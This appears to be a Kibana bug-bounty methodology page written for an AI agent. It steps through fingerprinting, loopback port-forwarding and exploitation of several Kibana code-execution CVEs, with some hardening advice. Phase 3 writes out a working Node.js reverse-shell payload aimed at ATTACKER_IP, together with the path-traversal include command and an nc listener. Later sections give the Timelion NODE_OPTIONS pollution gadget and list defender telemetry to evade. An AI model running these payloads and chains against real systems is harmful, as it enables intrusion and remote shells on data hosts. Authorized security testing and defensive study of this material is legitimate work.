---
technology: "Kibana"
kind: bug-bounty-methodology
audience: ai-agent
version: 1.2
source: "field-grounded THIN (1 evidence file; see internal coverage ledger) + upstream-verified: NVD CVE-2018-17246 + Elastic blog, NVD CVE-2019-7609 + mpgn PoC + Rapid7 module, CVE-2020-7013 via Elastic 6.8.9/7.7.0 advisory + Red Hat, 2026-11-12; enrichment 2026-12-02 added the current-year 8.x/9.x prototype-pollution + deserialization RCE family (CVE-2024-37285 ESA-2024-27/28, CVE-2025-25015 ESA-2025-06, CVE-2025-25014 ESA-2025-07, CVE-2025-2135 reporting-browser) verified against the NVD JSON API and Elastic security advisories; supplement 1 2026-12-15: CVE-2019-7610 audit-logger code execution (config-gated), CVE-2019-7608 Timelion-era XSS row, Timelion gadget mechanics — rewritten from aw-junaid/bug-bounty methodology (MIT; accessed 2026-12-15; facts verified against primary advisories), additions-only"
provenance: "corpus-grounded: 2 contributing writeups (internal coverage ledger, gate documented in header); upstream CVEs verified against primary sources during enrichment; basis of this page summarized from the unit ledger. Enrichment 2026-12-02: deepened every phase with expected outputs/decision points/evidence, added a triage table, VULNERABLE/SECURE pairs, noise discipline, a current-year-weighted CVE table, a falsifiable-claims closeout, and a References trail. Two corrections recorded: the old Phase 6 claim that the post-2020 surface is 'authenticated-only; hunt creds, not CVEs' is superseded by the 2024–2025 prototype-pollution RCE family (CVE-2025-25015 is reachable by the Viewer role below 8.17.1); the stray 'annalyzer' typo for the modern CVE successors is corrected to the named advisories. Sources consulted: NVD JSON API for all CVEs above, Elastic ESA-2025-06/ESA-2025-07/ESA-2024-27/28 advisories, GHSA-xpp5-m7fr-wp25, Snyk SNYK-JS-KIBANA-8382265, CISA KEV. Supplement 1 2026-12-15: aw-junaid/bug-bounty deltas (MIT; accessed 2026-12-15) — CVE-2019-7610/-7608 verified against GHSA records with the xpack.security.audit.enabled gate carried from the advisory; additions-only."
last-refresh: 2026-12-15
---

Companion page: [[kibana|Kibana overview]] — what the technology is and where you will meet it. Tool reference notes live in the separate tools vault; Appendix A names the relevant tools in prose.

# Kibana Bug Bounty Methodology

**Scope:** Kibana on 5601/tcp (exposed or loopback-behind-a-foothold), any version; saved-object and expression-evaluation abuse riding [[elasticsearch]] access. **Out of scope:** Elasticsearch's own REST surface ([[elasticsearch]]), Logstash pipelines, OpenSearch Dashboards (fork — same lineage, own advisory history; treat claims as unverified).

**Authorization:** presume written permission. Code execution lands on the ES host as a service user — confirm that is in scope before Phase 4. DESTRUCTIVE flags mark code-execution steps and any saved-object/Fleet/integration write.

**Evidence reality note:** one chain carries the whole weight here: loopback discovery → port-forward → version read → CVE-2018-17246 chain. The rest is upstream-verified advisory history, current-year advisories included (see Phase 6 and the CVE table).

## Where the money is (triage priority)

Work the version oracle first (Phase 1); the version number alone moves the target into exactly one of these buckets. Highest expected payout per request at the top.

| Priority | Class | Kibana shape | Precondition | Typical severity |
|---|---|---|---|---|
| 1 | Pre-auth expression/plugin RCE | Console LFI (<6.4.3/<5.6.13), Timelion (<6.6.1/<5.6.15) on an install with X-Pack security off | network reach to 5601; no login form | Critical |
| 2 | Modern prototype-pollution RCE | TSVB / ML / reporting / integration-assistant eval in 8.x–9.x; **CVE-2025-25015 reachable by the Viewer role** below 8.17.1 | low-privilege session (sometimes Viewer) | Critical |
| 3 | ES-pivot → Kibana code exec | write to the `.kibana` index + a vulnerable banner → saved-object RCE (CVE-2020-7013 era) | ES index-write (open 9200 or creds) | Critical |
| 4 | Fleet YAML deserialization RCE | CVE-2024-37285, 8.10.0–8.15.0, Fleet plugin parses a crafted YAML doc | authenticated Fleet/Integration privileges + `.kibana_ingest` write | High–Critical |
| 5 | Unauthenticated data exposure | anonymous Kibana whose saved dashboards/searches name internal hosts, indices, and credential-shaped fields | anonymous HTTP | High |
| 6 | Reporting-browser RCE | CVE-2025-2135 (Chromium V8 type confusion) in the headless browser behind PDF/PNG reporting | ability to trigger a report render | High |
| 7 | Credential harvest for modern auth | `kibana.yml`, keystore, service-account tokens → ES realm access → everything above | a foothold on the Kibana/ES host | High |
| 8 | Info disclosure | `/api/status` version oracle, verbose errors, over-shared saved objects | anonymous HTTP | Low–Med |

Phases 1–2 build the target map; Phases 3–6 are where the shells are; Phase 7 rounds out evidence and defense. Run them in order on a fresh target.

## Decision tree (one screen)

1. 5601 reachable (direct or via forward) → `GET /api/status` → version decides the era.
2. Version `>=6.4.3 and <6.6.1` (or <5.6.15) → Phase 4 Timelion.
3. Version `<6.4.3` / `<5.6.13` → Phase 3 Console LFI.
4. Version `<6.8.9` / `<7.7.0` + any write to ES `.kibana` index → Phase 5 TSVB.
5. `8.10.0`–`8.15.0` + Fleet/Integration privileges → Phase 6, CVE-2024-37285 (Fleet YAML deserialization).
6. `8.15.0`–`8.17.2` → Phase 6, CVE-2025-25015 (prototype pollution; **Viewer role suffices below 8.17.1**).
7. `8.3.0`–`8.17.5` / `8.18.0` / `9.0.0` → Phase 6, CVE-2025-25014 (prototype pollution via ML/reporting endpoints).
8. Fully patched (past 8.17.6 / 8.18.1 / 9.0.1) with real auth → Phase 6 credential hunt; the modern surface still ships CVEs, so re-match the exact banner before writing it off.

## Phase 1 — Fingerprinting (landing to version)

**Precondition:** a TCP path to 5601 — direct, or the loopback forward from Phase 2. One GET decides everything downstream, so spend the request deliberately and capture the raw response.

```bash
nmap -p5601,9200 -sV 198.51.100.10        # both halves of the stack at once
curl -s http://198.51.100.10:5601/api/status | jq '.version.number, (.status.overall.state // .state)'
```

Expected shapes:

```jsonc
// legacy (observed, 6.4.2), anonymous:
"6.4.2"
"green"
// modern 8.x, security on — /api/status may 401 or return a trimmed body:
// {"statusCode":401,"error":"Unauthorized","message":"..."}  → auth is enforced; pivot to Phase 6 creds
```

Read:
- The landing page (`/app/kibana`, or a redirect to `/login`) identifies the app. **A redirect to `/login` or a `401` on `/api/status` means X-Pack security is on** — every "unauthenticated attacker" gate in Phase 3/4 is already closed; go to Phase 6.
- **No login form on the landing page = X-Pack security off** = every "authenticated attacker" gate in the CVE list is already satisfied. This is the single highest-value observation on a legacy target.
- `/api/status` is the version oracle. On default pre-7.x installs it answers anonymously; hardened and modern installs may gate it, in which case `/login`'s page source (Swagger/webpack bundle hashes, `kbnBundleUrl` build id) still fingerprints the minor.
- 9201/9200 context: see [[elasticsearch]].

**Evidence to capture:** the full `/api/status` response (or the `401`), the `version.number`, the landing-page HTTP status and `Location` header, and a screenshot of either the open app or the login form. The version string + the auth posture is the finding's foundation — every later claim cites it.

## Phase 2 — Loopback pattern (the observed route)

**Precondition:** a shell on the ES/Kibana host (Kibana rarely faces the edge; it rides the ES host's internal trust). The chain is always: enumerate local listeners → forward → treat as a local web target.

```bash
# on the foothold: find it
ss -4ltn                        # observed — 127.0.0.1:5601 listening
# bring it to you
ssh -L 5601:127.0.0.1:5601 user@198.51.100.10 -N
```

Expected: `ss -4ltn` shows `127.0.0.1:5601 LISTEN` (and usually `127.0.0.1:9200` beside it — the stack travels together). After the forward, `curl -s http://127.0.0.1:5601/api/status` from your box returns the version JSON, confirming the tunnel.

Kibana-on-loopback is the deployment default for the same hosts that run ES loopback. Chisel/socat substitute when SSH egress is filtered. **Scope discipline:** a port-forward is a quiet, single-connection primitive — prefer it to re-exposing 5601 on `0.0.0.0`, which is itself a change to the target's exposure and may trip monitoring. **Evidence to capture:** the `ss` line proving loopback-only binding (this is itself the exposure finding — "5601 is not edge-exposed, it is reachable only post-foothold"), and the forwarded `/api/status` read.

## Phase 3 — Console LFI → RCE (CVE-2018-17246)

Kibana <6.4.3 and <5.6.13 (CVSS 9.8, **no authentication** — PR:N). The Console plugin's server endpoint includes a path you control; Node loads and executes the file. Observed chain (verbatim shape):

```bash
# 1) plant a JS payload anywhere the Kibana host can read (target-local write, shared mount, or a URL it can fetch)
cat > /tmp/shell.js <<'EOF'
(function(){
  var net = require("net"), cp = require("child_process"), sh = cp.spawn("/bin/sh", []);
  var c = new net.Socket();
  c.connect(9001, "ATTACKER_IP", function(){ c.pipe(sh.stdin); sh.stdout.pipe(c); sh.stderr.pipe(c); });
})();
EOF
# 2) include it through the Console API
curl -v --path-as-is \
  'http://127.0.0.1:5601/api/console/api_server?apis=../../../../../../../../tmp/shell.js'
# 3) catch the callback
nc -lvnp 9001
```

Expected: step 2 returns a `200`/`500` while the payload executes out-of-band; the proof is the inbound connection on 9001, not the HTTP response. A `404`/`400` with `{"statusCode":404,...}` means the plugin path or version does not match — re-read `version.number`.

DESTRUCTIVE. The payload runs as the kibana/elasticsearch service user. **Prereqs:** a file path Kibana can include AND you can populate — the observed chain wrote `/tmp` on the same host; without a local write, find any world-readable `.js` you can influence (uploads, caches, a URL it will fetch) before declaring the bug unexploitable. **Decision point:** no writable/includable path → the LFI is present but unproven; report the reachable endpoint as the finding and say so, rather than forcing a PoC. **Evidence to capture:** the `/api/status` version, the include request, and the callback showing `id`/`whoami` as the kibana user. One shot — do not loop the include; each success spawns a process on the host.

## Phase 4 — Timelion prototype pollution → RCE (CVE-2019-7609)

Kibana <5.6.15 and <6.6.1 (CVSS 10.0, **no authentication**; on CISA KEV since 2022-01-10). The Timelion visualizer evaluates expressions server-side; a crafted expression pollutes `Object.prototype` and chains to command execution. **Requirements:** access to the Timelion app (no real auth pre-X-Pack). Public PoCs — mpgn's repo and the Metasploit module `kibana_timelion_prototype_pollution_rce` — take a URL and a listener.

Payload shape: a Timelion expression whose `.props()` argument performs the prototype assignment (`__proto__.sourceURL`/`env` gadget), then triggering evaluation — use the published PoC rather than hand-rolling; the expression quoting is finicky and the gadget depends on the canvas/worker spawn path. DESTRUCTIVE — same service-user shell.

Expected: the exploit posts the polluting expression, then the pollution gadget causes Node to spawn your reverse shell on the next evaluation; proof is the callback. **Decision point:** if the Timelion app 404s but the version is in range, X-Pack may be fronting it — confirm the auth posture from Phase 1 before concluding "not vulnerable." **Evidence to capture:** version, the PoC invocation (tool + target URL, redacted), and the callback. Run the PoC once.

## Phase 5 — Saved-object / TSVB write → RCE (CVE-2020-7013)

Kibana <6.8.9 and <7.7.0 (CVSS 7.2, **authenticated** — PR:H; an attacker who can create TSVB visualizations). Prototype pollution in TSVB; the gate is **write access to the Kibana index** — i.e., this is the ES-pivot CVE: with credentials or an open 9200 ([[elasticsearch]] Phase 2-4), a crafted document written to the `.kibana` space executes code when Kibana evaluates it.

Cross-reference the ES write primitive first; if you have it and the banner is in range, this is the shortest path to the ES host shell. **Decision point:** confirm the `.kibana` index is writable by the account/token you hold (`PUT .kibana/_doc/...` returns `"result":"created"`) before crafting the TSVB payload — no write, no chain. **Evidence to capture:** the written saved object (the `_id` and the request), plus the callback — for an ES-pivot finding the write source *is* the report, because it proves the chain crossed from ES into Kibana code execution. DESTRUCTIVE; one write, and note it for cleanup.

## Phase 6 — Modern surface (8.x / 9.x): the current prototype-pollution family

The post-2020 surface is **no longer "authenticated-only, hunt creds not CVEs."** 2024–2025 brought a live prototype-pollution + deserialization RCE family in supported 8.x/9.x lines, one of which (CVE-2025-25015) is reachable by the lowest-privilege **Viewer** role. Match the exact banner and test in this order.

### 6.1 Auth and privilege read

- Real authentication (ES realms) gates the surface. Enumerate the privileges of the account you hold before assuming you cannot reach an endpoint — the Viewer role is enough for CVE-2025-25015 below 8.17.1.
- Credential hunt transfers from [[elasticsearch]] Phase 2 (`ELASTICURI`-style env, `kibana.yml`, the Kibana keystore, service-account tokens). A service token with Fleet/Integration scope unlocks 6.2 and 6.3.

### 6.2 CVE-2024-37285 — Fleet YAML deserialization RCE (8.10.0–8.15.0, fixed 8.15.1)

Insecure deserialization (CWE-502) when the Fleet plugin parses a crafted YAML document. **Preconditions (all required):** on Elasticsearch, `write` on the `.kibana_ingest*` system indices with `allow_restricted_indices: true`; in Kibana, any one of Fleet `All`, Integration `Read`/`All`, or the `fleet-setup` privilege via the Fleet Server service-account token. Authenticated and privilege-heavy (PR:H), so this is a post-foothold / insider-scope finding, not a drive-by. **Evidence:** the version, the privilege set you hold, the crafted-document request, and code-exec proof.

### 6.3 CVE-2025-25015 — prototype pollution via crafted file upload (8.15.0–8.16.5 and 8.17.0–8.17.2; fixed 8.16.6 / 8.17.3)

CVSS 9.9. Prototype pollution reached through a crafted file upload and specifically crafted HTTP requests. **Privilege gate is the story:** for `>=8.15.0 and <8.17.1` it is exploitable by the **Viewer role**; only for 8.17.1–8.17.2 does it require a role carrying all of `fleet-all`, `integrations-all`, and `actions:execute-advanced-connectors`. Self-managed Basic/Platinum licences are not affected; self-managed Enterprise and Elastic Cloud are (on Cloud, code execution is confined to the Kibana container by seccomp-bpf + AppArmor). **Documented mitigation / tell:** `xpack.integration_assistant.enabled: false` disables the vulnerable functionality — its presence in `kibana.yml` tells you a defender already knew. **Evidence:** version, the role you authenticated as (prove Viewer suffices if below 8.17.1), the upload/HTTP request, and code-exec proof — container-confined on Cloud, so frame impact accordingly.

### 6.4 CVE-2025-25014 — prototype pollution via ML/reporting endpoints (8.3.0–8.17.5, 8.18.0, 9.0.0; fixed 8.17.6 / 8.18.1 / 9.0.1)

CVSS 9.1 (PR:H). Prototype pollution via crafted HTTP requests to the **machine-learning and reporting** endpoints. Higher privilege than 25015. **Evidence:** version, the ML/reporting request, code-exec proof.

### 6.5 CVE-2025-2135 — reporting-browser RCE (Chromium V8 type confusion)

The headless Chromium behind PDF/PNG reporting carries upstream V8 bugs; CVE-2025-2135 is fixed in Kibana 7.17.29 / 8.17.8 / 8.18.3 / 9.0.3. Reachable by anyone who can trigger a report render against attacker-influenced content. Treat it as a second-stage primitive when reporting is enabled and you can steer what the browser loads. **Scope note:** report rendering spawns a browser job — trigger it once, not in a loop.

### 6.6 General modern discipline

- Check space/feature privileges: saved-object *editing* is the prize; read-only spaces and Dashboard-only mode mostly cannot reach the evaluation endpoints — but **read-only mode restricts editing, not the vulnerable eval paths of the affected eras**, so never accept "it's read-only" as patch posture for anything below the fix lines above.
- Unpatched 7.x–9.x minors still ship real CVEs — match the exact banner against Elastic's advisory index before writing it off; do not generalize from memory.

## Phase 7 — Defense and validation notes

- **Finding shape:** `/api/status` screenshot + version + PoC callback (whoami output as the kibana user). For the ES-pivot (Phase 5), show the written saved object AND the callback — the write source is the report. For the modern family (Phase 6), show the version, the exact privilege/role used, and the code-exec proof (container-confined on Elastic Cloud — say so).
- **Defender telemetry (note and avoid):** `/api/console/api_server` with `../` runs, Timelion/TSVB expression posts with `__proto__`/`constructor` strings, writes to `.kibana-*` / `.kibana_ingest*` indices from non-Kibana service accounts, Fleet YAML/integration uploads, report-render spikes, and node processes spawning `/bin/sh`.
- **Hardening:** patch past 6.4.3/6.6.1/7.7.0 and the modern fix lines (8.15.1 / 8.16.6 / 8.17.3 / 8.17.6 / 8.18.1 / 9.0.1, and 7.17.29/8.17.8/8.18.3/9.0.3 for the reporting browser); enable X-Pack security (Basic-tier free since 6.8/7.1 — [[elasticsearch]]); bind 5601 to loopback and front it with an authenticating reverse proxy; restrict `.kibana`/`.kibana_ingest` index writes to the Kibana service account only; set `xpack.integration_assistant.enabled: false` where the integration assistant is unused.

## VULNERABLE / SECURE pairs

Kibana is the product, not your code — but its failure modes are configuration and the generic prototype-pollution sink its CVEs all embody. These are the shapes to recognize and to cite in remediation.

### Exposure and auth posture (`kibana.yml`)

```yaml
# VULNERABLE — faces the network with no native auth; every legacy CVE gate is open
server.host: "0.0.0.0"
# xpack.security.enabled unset/false  → no login, anonymous eval endpoints

# SECURE — loopback-bound, security on, fronted by an authenticating proxy
server.host: "127.0.0.1"
xpack.security.enabled: true
xpack.integration_assistant.enabled: false   # disables the CVE-2025-25015 path when unused
```

### The ES-pivot enabler (Elasticsearch role)

```jsonc
// VULNERABLE — a non-Kibana account can write Kibana's saved objects → Phase 5 chain
{ "indices": [ { "names": [".kibana*"], "privileges": ["read", "write", "index"] } ] }

// SECURE — only the kibana_system service account writes .kibana*; app roles get read at most
{ "indices": [ { "names": ["logs-*"], "privileges": ["read"] } ] }   // no .kibana write
```

### The prototype-pollution sink (the class behind TSVB/ML/reporting CVEs)

```javascript
// VULNERABLE — server deep-merges attacker-controlled JSON into a real object
function merge(target, source) {
  for (const k in source) {
    if (source[k] && typeof source[k] === "object") merge(target[k] = target[k] || {}, source[k]);
    else target[k] = source[k];              // k === "__proto__" pollutes Object.prototype
  }
}
// attacker body: {"__proto__": {"<gadget-field>": "<attacker JS / argv>"}} → gadget fires on later eval

// SECURE — reject pollution keys, accumulate on a null-prototype object
const FORBIDDEN = new Set(["__proto__", "constructor", "prototype"]);
function merge(target, source) {
  const out = Object.create(null);           // no prototype to pollute
  for (const k of Object.keys(source)) {
    if (FORBIDDEN.has(k)) continue;
    out[k] = source[k];
  }
  return Object.assign(target, out);
}
```

The vulnerable shape is illustrative of the class, not a verbatim Kibana internal — but it is exactly why `__proto__`/`constructor` in a saved-object, TSVB, ML, or integration payload is the probe, and why the published PoCs pair a pollution write with a Node spawn gadget.

## Noise and scope discipline (what NOT to do at volume)

- **The version oracle is one request.** `/api/status` answers in a single GET — do not endpoint-scan 5601 to "confirm Kibana." The version decides the phase; everything else is noise in the defender's logs.
- **Never bulk-write `.kibana`.** Mass saved-object writes or fuzzing the saved-object APIs corrupts dashboards and is destructive. The Phase 5 chain is one crafted write, logged for cleanup.
- **Run each RCE PoC once.** Console LFI, Timelion, TSVB, and the modern family each spawn a process (or a browser job) on the ES host per success. One callback proves the bug; a loop is a mini-DoS on a production data node.
- **Reporting renders are expensive.** The CVE-2025-2135 path triggers a headless-browser job — trigger a single render, never a batch.
- **Gate every state change.** Saved-object writes, Fleet package installs, and integration uploads are DESTRUCTIVE — gate them explicitly, record the artifact's id, and clean up.
- **Prefer the forward to re-exposure.** Port-forward loopback 5601 rather than rebinding it to `0.0.0.0`; changing the target's exposure is itself an action and a detection risk.

## CVE quick table (verified; current-year weighted)

Legacy rows are one line of context; the live techniques are the 2024–2025 family. Fixed-version and precondition data verified against the NVD JSON API and Elastic advisories during enrichment (2026-12-02).

| CVE | Affected | Fixed | Auth / precondition | Mechanism |
|---|---|---|---|---|
| CVE-2025-25014 | 8.3.0–8.17.5, 8.18.0, 9.0.0 | 8.17.6 / 8.18.1 / 9.0.1 | authenticated (PR:H) | Prototype pollution via ML/reporting endpoints → RCE (CVSS 9.1) |
| CVE-2025-25015 | 8.15.0–8.16.5, 8.17.0–8.17.2 | 8.16.6 / 8.17.3 | **Viewer role below 8.17.1**; else fleet-all+integrations-all+advanced-connectors | Prototype pollution via crafted file upload / HTTP → RCE (CVSS 9.9); container-confined on Elastic Cloud |
| CVE-2025-2135 | 7.x≤7.17.28, 8.0.0–8.18.2, 9.0.0–9.0.2 | 7.17.29 / 8.17.8 / 8.18.3 / 9.0.3 | ability to trigger a report render | Chromium V8 type confusion in the reporting browser → heap corruption/RCE |
| CVE-2024-37285 | 8.10.0–8.15.0 | 8.15.1 | authenticated, Fleet/Integration privs + `.kibana_ingest` write | Fleet YAML deserialization (CWE-502) → RCE (Elastic CVSS 9.1 / NVD 7.2) |
| CVE-2020-7013 | <6.8.9, 7.0.0–7.6.x | 6.8.9 / 7.7.0 | authenticated, TSVB-create privilege | TSVB prototype pollution → RCE (one line of context; ES-pivot CVE) |
| CVE-2019-7609 | <5.6.15, 6.0.0–6.6.0 | 5.6.15 / 6.6.1 | none (CISA KEV) | Timelion arbitrary code execution (one line of context) |
| CVE-2018-17246 | 5.0.0–5.6.12, 6.0.0–6.4.2 | 5.6.13 / 6.4.3 | none | Console plugin local file inclusion → RCE (one line of context) |

## Coverage closeout — falsifiable claims

Frame "done" as claims you attacked and could not break. For each, record the method, the request, the result — and the boundary you did not cross, so any residual-risk note stays honest.

| Claim you tried to prove | Rejected (secure) if |
|---|---|
| 5601 answers anonymously and leaks a version | `/api/status` 401s / redirects to `/login` on every path, and the landing page shows a login form |
| The banner lands in a legacy-RCE window (Phases 3–4) | `version.number` is ≥ the fix line for every legacy CVE and X-Pack security is on |
| A writable `.kibana`/`.kibana_ingest` turns ES access into Kibana RCE | no account/token you hold can write those indices (`PUT` returns 403) |
| A low-privilege (incl. Viewer) session reaches a modern prototype-pollution sink | banner is past 8.16.6 / 8.17.3 / 8.17.6 / 8.18.1 / 9.0.1 and the role lacks the gated privileges |
| Fleet/integration parsing deserializes attacker YAML | banner ≥ 8.15.1, or you hold none of the required Fleet/Integration privileges |
| Report rendering can be steered to attacker content | reporting is disabled, or the browser is past 7.17.29 / 8.17.8 / 8.18.3 / 9.0.3 |
| A code-exec PoC runs as the service user | every in-range PoC produces no callback and no process spawn |

The claim you can rarely close from outside: whether a *credential* on the host would unlock the modern family — that is a function of the foothold you have, not a property of the Kibana you can see. Name it as a precondition on the engagement, not a verdict on the target.

## Appendix A — Tooling (named in prose)

- **nmap** — 5601/9200 service detection; the stack arrives together.
- **curl / jq** — `/api/status` version oracle and all endpoint probing; `--path-as-is` for the LFI.
- **ss / netstat** — loopback listener discovery on the foothold (observed: `ss -4ltn`).
- **ssh -L / chisel / socat** — port-forward the loopback instance.
- **Metasploit** (Timelion module) and **mpgn's CVE-2019-7609 PoC** — published, maintained exploit paths.
- **nc** — reverse-shell listener for the RCE chains.
- References: see the `## References` trail below — all rows upstream-verified for this page.

## Appendix B — Quick reference

```bash
# version oracle (the era fork)
curl -s http://198.51.100.10:5601/api/status | jq '.version.number'
# loopback pattern (observed)
ssh -L 5601:127.0.0.1:5601 user@198.51.100.10 -N
# Console LFI era (<6.4.3/<5.6.13)
curl --path-as-is 'http://127.0.0.1:5601/api/console/api_server?apis=../../../../../../../../tmp/shell.js'
# Timelion era (<5.6.15/<6.6.1): PoC + listener
nc -lvnp 9001   # then run the published CVE-2019-7609 exploit against :5601
# modern era (8.x/9.x): read the banner, then match the table
#   8.15.0–8.17.2 → CVE-2025-25015 (Viewer-reachable <8.17.1)
#   8.3.0–8.17.5  → CVE-2025-25014 (ML/reporting)
#   8.10.0–8.15.0 → CVE-2024-37285 (Fleet YAML, authenticated)
```

## References

Primary sources consulted during enrichment (2026-12-02):

- NVD, CVE-2018-17246 (Console plugin LFI, <6.4.3/<5.6.13, CVSS 9.8) — https://nvd.nist.gov/vuln/detail/CVE-2018-17246
- NVD, CVE-2019-7609 (Timelion arbitrary code execution, <5.6.15/<6.6.1, CVSS 10.0; CISA KEV 2022-01-10) — https://nvd.nist.gov/vuln/detail/CVE-2019-7609
- NVD, CVE-2020-7013 (TSVB prototype pollution, <6.8.9/<7.7.0, authenticated, CVSS 7.2) — https://nvd.nist.gov/vuln/detail/CVE-2020-7013
- NVD, CVE-2024-37285 (Fleet YAML deserialization, 8.10.0–8.15.0, fixed 8.15.1) — https://nvd.nist.gov/vuln/detail/CVE-2024-37285
- Snyk, SNYK-JS-KIBANA-8382265 (CVE-2024-37285 precondition detail: `.kibana_ingest` write + Fleet/Integration privileges) — https://security.snyk.io/vuln/SNYK-JS-KIBANA-8382265
- NVD, CVE-2025-25015 (prototype pollution via file upload, 8.15.0–8.16.5/8.17.0–8.17.2, fixed 8.16.6/8.17.3, CVSS 9.9) — https://nvd.nist.gov/vuln/detail/CVE-2025-25015
- Elastic ESA-2025-06 (Kibana 8.17.3 security update — CVE-2025-25015 version ranges, Viewer-role gate, `xpack.integration_assistant.enabled` workaround) — https://discuss.elastic.co/t/kibana-8-17-3-security-update-esa-2025-06/375441
- NVD, CVE-2025-25014 (prototype pollution via ML/reporting, 8.3.0–8.17.5/8.18.0/9.0.0, fixed 8.17.6/8.18.1/9.0.1, CVSS 9.1) — https://nvd.nist.gov/vuln/detail/CVE-2025-25014
- GitHub Advisory GHSA-xpp5-m7fr-wp25 (CVE-2025-25014; links ESA-2025-07) — https://github.com/advisories/GHSA-xpp5-m7fr-wp25
- Elastic ESA-2025-07 (Kibana 8.17.6 / 8.18.1 / 9.0.1 security update — CVE-2025-25014) — https://discuss.elastic.co/t/kibana-8-17-6-8-18-1-or-9-0-1-security-update-esa-2025-07/377868
- NVD, CVE-2025-2135 (Chromium V8 type confusion; Kibana reporting browser fixed 7.17.29/8.17.8/8.18.3/9.0.3) — https://nvd.nist.gov/vuln/detail/CVE-2025-2135
- Elastic Product Security (advisory index / ESA process) — https://www.elastic.co/community/security

## Supplement 1 — 2026-12-15 (aw-junaid/bug-bounty deltas, additions-only)

Source: aw-junaid/bug-bounty ELK Stack methodology + Elasticsearch cheatsheet (Kibana sections), rewritten (MIT; accessed 2026-12-15; facts verified against GHSA records). Diff verdict: the Timelion CVE-2019-7609 chain, the loopback/port-forward route, the `/api/status` oracle, the kibana.yml credential hunt, and the saved-object ES-pivot all map to Phases 1–6 — skipped as covered. Surviving deltas: the two 2019 companion CVEs the quick table omits, and the Timelion gadget mechanics Phase 4 defers to "the published PoC". The source's exposure statistics and Logstash material are out of scope here (Logstash has no vault unit — reported to the owner).

- **CVE-2019-7610 (GHSA-rrx3-4wcg-f297, CVSS 9.0, CWE-77)** — arbitrary code execution in the **security audit logger**, Kibana < 6.6.1 (< 5.6.15 on the 5.x line): a crafted request that lands in the audit log executes JavaScript with the Kibana process's permissions. Hard config gate: `xpack.security.audit.enabled: true` must be set — which makes the affected subset exactly the X-Pack-on instances where the Phase 4 unauth gate was closed. Read `kibana.yml` (Phase 6.1) before claiming it; on an audit-enabled legacy instance this is the remaining 2019-era code-exec path.
- **CVE-2019-7608 (GHSA-24qm-h8fv-cv5c, CVSS 6.1, CWE-79)** — the Timelion-era XSS, same version bands as 7609 (< 5.6.15 / < 6.6.1): attacker-supplied content executes in other users' Kibana sessions, exposing their data and destructive actions. On X-Pack-on instances it is the surviving 2019 attack — steal a session instead of RCE; treat as the chainable fallback when the Phase 4 PoC finds security enabled.
- **Timelion gadget mechanics (fills in Phase 4's "use the published PoC")** — the classic payload's two-stage shape, worth knowing for trigger diagnosis: the expression's `.props()` writes the payload into `__proto__.env.AAAA` and sets `__proto__.env.NODE_OPTIONS` to `--require /proc/self/environ`; execution fires when Kibana later spawns a fresh Node process (the Canvas app load in the published chain), because the polluted environment is then loaded as a module. Diagnostic consequence: a 200 on the Timelion POST is not the proof — the callback after loading a process-spawning page (Canvas) is. One shot; Phase 4 discipline unchanged.
